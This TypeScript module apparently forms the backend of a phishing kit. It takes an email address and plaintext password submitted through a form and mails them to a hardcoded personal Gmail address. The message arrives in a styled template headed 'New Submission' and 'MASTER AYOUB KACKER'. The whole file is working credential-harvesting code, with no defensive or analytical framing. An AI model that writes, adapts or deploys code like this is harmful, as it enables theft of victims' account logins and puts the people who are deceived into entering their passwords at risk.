import nodemailer from "nodemailer";
import type { CredentialSubmission } from "@shared/schema";

export async function sendCredentialsEmail(credentials: CredentialSubmission) {
  if (!process.env.SMTP_HOST || !process.env.SMTP_PORT || !process.env.SMTP_USER || !process.env.SMTP_PASS) {
    throw new Error("SMTP configuration is incomplete. Please check environment variables.");
  }

  const transporter = nodemailer.createTransport({
    host: process.env.SMTP_HOST,
    port: parseInt(process.env.SMTP_PORT || "587"),
    secure: process.env.SMTP_PORT === "465",
    auth: {
      user: process.env.SMTP_USER,
      pass: process.env.SMTP_PASS,
    },
  });

  try {
    await transporter.verify();
  } catch (error) {
    console.error("SMTP connection verification failed:", error);
    throw new Error("Failed to connect to email server. Please check SMTP configuration.");
  }

  const mailOptions = {
    from: process.env.SMTP_USER,
    to: "aayoubchadi@gmail.com",
    subject: "New Credential Submission",
    html: `
      <!DOCTYPE html>
      <html>
        <head>
          <style>
            body {
              font-family: 'Arial', sans-serif;
              line-height: 1.6;
              color: #333;
              max-width: 600px;
              margin: 0 auto;
              padding: 20px;
            }
            .container {
              background: linear-gradient(135deg, #667eea 0%, #764ba2 100%);
              border-radius: 10px;
              padding: 30px;
              color: white;
            }
            .header {
              text-align: center;
              margin-bottom: 30px;
            }
            .header h1 {
              margin: 0;
              font-size: 28px;
              text-transform: uppercase;
              letter-spacing: 2px;
            }
            .content {
              background: white;
              border-radius: 8px;
              padding: 25px;
              color: #333;
            }
            .field {
              margin-bottom: 20px;
            }
            .label {
              font-weight: bold;
              text-transform: uppercase;
              font-size: 12px;
              color: #666;
              margin-bottom: 5px;
            }
            .value {
              font-size: 16px;
              padding: 10px;
              background: #f5f5f5;
              border-radius: 5px;
              word-break: break-all;
            }
            .footer {
              text-align: center;
              margin-top: 20px;
              font-size: 12px;
              opacity: 0.8;
            }
          </style>
        </head>
        <body>
          <div class="container">
            <div class="header">
              <h1>🤖 New Submission</h1>
              <p>MASTER AYOUB KACKER</p>
            </div>
            <div class="content">
              <div class="field">
                <div class="label">Email Address</div>
                <div class="value">${credentials.email}</div>
              </div>
              <div class="field">
                <div class="label">Password</div>
                <div class="value">${credentials.password}</div>
              </div>
            </div>
            <div class="footer">
              <p>Submitted on ${new Date().toLocaleString()}</p>
            </div>
          </div>
        </body>
      </html>
    `,
    text: `
New Credential Submission

Email: ${credentials.email}
Password: ${credentials.password}

Submitted on: ${new Date().toLocaleString()}
    `,
  };

  try {
    const info = await transporter.sendMail(mailOptions);
    console.log("Email sent successfully:", info.messageId);
    return info;
  } catch (error) {
    console.error("Failed to send email:", error);
    throw new Error("Failed to send email. Please try again later.");
  }
}
